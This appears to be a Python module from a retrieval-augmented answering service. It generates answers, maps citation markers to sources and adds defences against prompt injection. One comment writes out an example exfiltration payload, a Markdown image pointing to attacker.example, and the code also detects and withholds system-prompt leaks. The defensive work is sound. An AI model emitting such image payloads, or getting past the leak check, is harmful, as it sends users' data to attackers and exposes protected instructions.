"""The answer generator and the citation mapper (TASK-10.04).

``AnswerGenerator.answer(question, chunks)``:

1. builds the numbered sources (``ContextBuilder``); with **no source** it answers
   ``NOT_FOUND_ANSWER`` at once, without calling the model;
2. renders the versioned prompt and asks the model;
3. maps the citations (``map_citations``) and classifies the answer.

The citation mapper keeps only what can be trusted:

* markers are found as ``[S1]``, ``[s 2]`` or grouped ``[S1, S3]`` / ``[S1; S3]``; a run of
  adjacent markers is rewritten as one unit (``[S1, S3] [S1]`` → ``[S1][S3]``, repeats
  collapse), so removing a forged label never glues the next marker to the word before;
* a label that was **not supplied** (``[S9]`` with 3 sources, a forged or mistyped one) is
  removed from the text and reported in ``dropped_markers``; it never becomes a citation;
* each supplied label that is cited becomes one ``Citation`` (first appearance order):
  chunk, document, filename, pages, section, a short snippet of the chunk, the score;
  values fit the ``message_citations`` columns;
* an answer that is the not-found sentence (tolerating quotes, case and a missing final
  period) is stored as exactly ``NOT_FOUND_ANSWER``, with no citations;
* any other answer without a valid citation is flagged ``no_valid_citations``: the client
  can warn that it is not grounded in a source.

Before mapping (TASK-10.07): images are removed from the answer (a rendered image
would fetch an attacker's URL), and an answer that repeats a sentence of the system
prompt word for word is withheld (``WITHHELD_ANSWER``, status ``withheld``, no
citations).

The model's own failures (``LLMUnavailableError``, ``LLMRequestError``) propagate; an empty
answer is one (``LLMUnavailableError``): it is never shown as "not found".
"""

import re
import uuid
from collections.abc import Sequence
from dataclasses import dataclass, field
from enum import StrEnum

from app.core.logging import get_logger
from app.rag.generation.context import BuiltContext, ContextBuilder, Source
from app.rag.generation.prompts import ANSWER_PROMPT, NOT_FOUND_ANSWER, render_answer_prompt
from app.rag.llm import LLMProvider, LLMUnavailableError, Usage
from app.rag.retrieval.hydrate import RetrievedChunk

logger = get_logger("cortex.answer")

SNIPPET_CHARS = 300  # shown under the answer; the column allows 1000
FILENAME_MAX = 255  # message_citations.document_filename
SECTION_MAX = 1000  # message_citations.section_path

# A bracket holding one or more labels: [S1], [ s 2 ], [S1, S3], [S1; S3].
_GROUP = r"\[\s*S\s*\d+\s*(?:[,;]\s*S\s*\d+\s*)*\]"
# A run of adjacent groups ("[S9][S1]", "[S1] [S2]") is rewritten as one unit, so the space
# before the run survives when any of its labels does.
_MARKER_RUN = re.compile(rf"(?P<space>[ \t]*)(?P<run>{_GROUP}(?:[ \t]*{_GROUP})*)", re.IGNORECASE)
_LABEL = re.compile(r"S\s*(\d+)", re.IGNORECASE)


class AnswerStatus(StrEnum):
    ANSWERED = "answered"
    NOT_FOUND = "not_found"
    WITHHELD = "withheld"  # the model repeated its instructions (TASK-10.07)


# Shown instead of an answer that repeats the system prompt.
WITHHELD_ANSWER = "I can't share my instructions. Please ask a question about the documents."

# Markdown images and HTML <img> tags: a rendered image fetches its URL, so an injected
# ![x](https://attacker.example/?data=...) would send data out (TASK-10.07).
_MARKDOWN_IMAGE = re.compile(r"!\[([^\]\n]*)\]\([^)\n]*\)")
_HTML_IMAGE = re.compile(r"<\s*img\b[^>]*>", re.IGNORECASE)
_SENTENCE_END = re.compile(r"(?<=[.:;])\s+")
LEAK_PROBE_MIN_CHARS = 40


def _normal(text: str) -> str:
    return " ".join(text.split()).casefold()


def _leak_probes(system: str) -> tuple[str, ...]:
    """Distinctive sentences of the system prompt (not the not-found sentence, which an
    answer may legitimately contain)."""
    not_found = _normal(NOT_FOUND_ANSWER)
    probes: list[str] = []
    for line in system.splitlines():
        for sentence in _SENTENCE_END.split(line.strip().removeprefix("- ")):
            probe = _normal(sentence)
            if len(probe) >= LEAK_PROBE_MIN_CHARS and probe not in not_found:
                probes.append(probe)
    return tuple(probes)


_ANSWER_PROMPT_PROBES = _leak_probes(ANSWER_PROMPT.system)


def leaks_prompt(text: str, probes: Sequence[str] = _ANSWER_PROMPT_PROBES) -> bool:
    """True when the text repeats a sentence of the system prompt word for word (spacing and
    case aside). A paraphrase is not caught: this is one layer, not a guarantee."""
    answer = _normal(text)
    return any(probe in answer for probe in probes)


def strip_images(text: str) -> str:
    """Markdown images become their alt text; HTML <img> tags disappear."""
    return _HTML_IMAGE.sub("", _MARKDOWN_IMAGE.sub(r"\1", text))


@dataclass(frozen=True, slots=True)
class Citation:
    marker: int  # the n of [Sn]
    chunk_id: uuid.UUID
    document_id: uuid.UUID
    knowledge_base_id: uuid.UUID
    document_filename: str
    page_start: int | None
    page_end: int | None
    section_path: str | None
    snippet: str
    relevance_score: float  # the chunk's final retrieval score (reranker's when reranked)


@dataclass(frozen=True, slots=True)
class MappedAnswer:
    text: str
    status: AnswerStatus
    citations: list[Citation]
    dropped_markers: list[str]  # labels cited but never supplied, e.g. ["S9"]

    @property
    def no_valid_citations(self) -> bool:
        return self.status is AnswerStatus.ANSWERED and not self.citations


@dataclass(frozen=True, slots=True)
class Answer:
    text: str
    status: AnswerStatus
    citations: list[Citation]
    dropped_markers: list[str]
    no_valid_citations: bool
    sources: int  # numbered sources supplied to the model
    model: str | None = None  # None: the model was not called (no sources)
    prompt_version: str | None = None
    usage: Usage | None = None
    latency_ms: float = 0.0  # the model's
    truncated: bool = False  # cut at max_tokens
    omitted: list[uuid.UUID] = field(default_factory=list)  # chunks left out by the budget


def map_citations(text: str, context: BuiltContext) -> MappedAnswer:
    if is_not_found(text):
        return MappedAnswer(NOT_FOUND_ANSWER, AnswerStatus.NOT_FOUND, [], [])

    cited: dict[int, Citation] = {}
    dropped: list[str] = []

    def rewrite(match: re.Match[str]) -> str:
        kept: list[int] = []
        for raw in _LABEL.findall(match.group("run")):
            number = int(raw)
            source = context.source(f"S{number}")
            if source is None:
                if f"S{number}" not in dropped:
                    dropped.append(f"S{number}")
                continue
            if number not in kept:
                kept.append(number)
            cited.setdefault(number, citation(number, source))
        if not kept:
            return ""  # the markers and the space before them disappear
        return match.group("space") + "".join(f"[S{n}]" for n in kept)

    rewritten = _MARKER_RUN.sub(rewrite, text).strip()
    return MappedAnswer(rewritten, AnswerStatus.ANSWERED, list(cited.values()), dropped)


def strip_citation_markers(text: str) -> str:
    """The text without any ``[S#]`` markers (for reuse where labels mean nothing, such as
    the conversation history given to the question condenser)."""
    return _MARKER_RUN.sub("", text).strip()


def is_not_found(text: str) -> bool:
    def normal(value: str) -> str:
        return value.strip().strip("\"'").strip().rstrip(".").strip().casefold()

    return normal(text) == normal(NOT_FOUND_ANSWER)


def citation(marker: int, source: Source) -> Citation:
    chunk = source.chunk
    return Citation(
        marker=marker,
        chunk_id=chunk.chunk_id,
        document_id=chunk.document_id,
        knowledge_base_id=chunk.knowledge_base_id,
        document_filename=_cap(chunk.document_filename, FILENAME_MAX),
        page_start=chunk.page_start,
        page_end=chunk.page_end if chunk.page_start is not None else None,
        section_path=_cap(chunk.section_path, SECTION_MAX) if chunk.section_path else None,
        snippet=snippet(chunk.text),
        relevance_score=chunk.score,
    )


def snippet(text: str, limit: int = SNIPPET_CHARS) -> str:
    """The start of the passage on one line, cut at a word boundary."""
    flat = " ".join(text.split())
    if len(flat) <= limit:
        return flat
    cut = flat[: limit - 1]
    if " " in cut:
        cut = cut[: cut.rindex(" ")]
    return cut.rstrip(" ,;:") + "…"


def _cap(value: str, limit: int) -> str:
    return value if len(value) <= limit else value[: limit - 1] + "…"


class AnswerGenerator:
    def __init__(
        self,
        llm: LLMProvider,
        builder: ContextBuilder,
        *,
        max_tokens: int | None = None,
        temperature: float | None = None,
    ) -> None:
        self._llm = llm
        self._builder = builder
        self._max_tokens = max_tokens
        self._temperature = temperature

    async def answer(self, question: str, chunks: Sequence[RetrievedChunk]) -> Answer:
        context = self._builder.build(chunks)
        if not context.sources:
            return Answer(
                text=NOT_FOUND_ANSWER,
                status=AnswerStatus.NOT_FOUND,
                citations=[],
                dropped_markers=[],
                no_valid_citations=False,
                sources=0,
                omitted=list(context.omitted),
            )
        prompt = render_answer_prompt(question, context)
        completion = await self._llm.complete(
            prompt.messages, max_tokens=self._max_tokens, temperature=self._temperature
        )
        text = strip_images(completion.text)
        if not text.strip():
            raise LLMUnavailableError("The language model returned an empty answer.")
        if leaks_prompt(text):
            # Never the answer's text in the log: it holds the leaked instructions.
            logger.warning("answer.withheld", reason="prompt_leak", model=completion.model)
            mapped = MappedAnswer(WITHHELD_ANSWER, AnswerStatus.WITHHELD, [], [])
        else:
            mapped = map_citations(text, context)
        return Answer(
            text=mapped.text,
            status=mapped.status,
            citations=mapped.citations,
            dropped_markers=mapped.dropped_markers,
            no_valid_citations=mapped.no_valid_citations,
            sources=len(context.sources),
            model=completion.model,
            prompt_version=prompt.version,
            usage=completion.usage,
            latency_ms=completion.latency_ms,
            truncated=completion.truncated,
            omitted=list(context.omitted),
        )
